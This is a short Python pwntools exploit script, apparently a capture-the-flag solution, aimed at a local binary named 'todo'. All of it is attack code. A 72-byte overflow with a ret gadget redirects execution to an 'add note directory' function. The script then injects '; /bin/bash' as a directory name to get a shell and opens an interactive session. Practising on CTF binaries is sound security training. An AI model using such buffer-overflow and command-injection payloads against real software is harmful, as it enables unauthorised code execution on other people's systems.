from pwn import *

elf = ELF('./todo')
p = process('./todo')

rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0]

add_note_dir_addr = 0x401360
offset = 72

payload = b'A' * offset + p64(ret) + p64(add_note_dir_addr)

p.sendline(b'1')
p.sendline(payload)
p.recvuntil(b'Enter directory name')
p.sendline(b'; /bin/bash')
p.interactive()
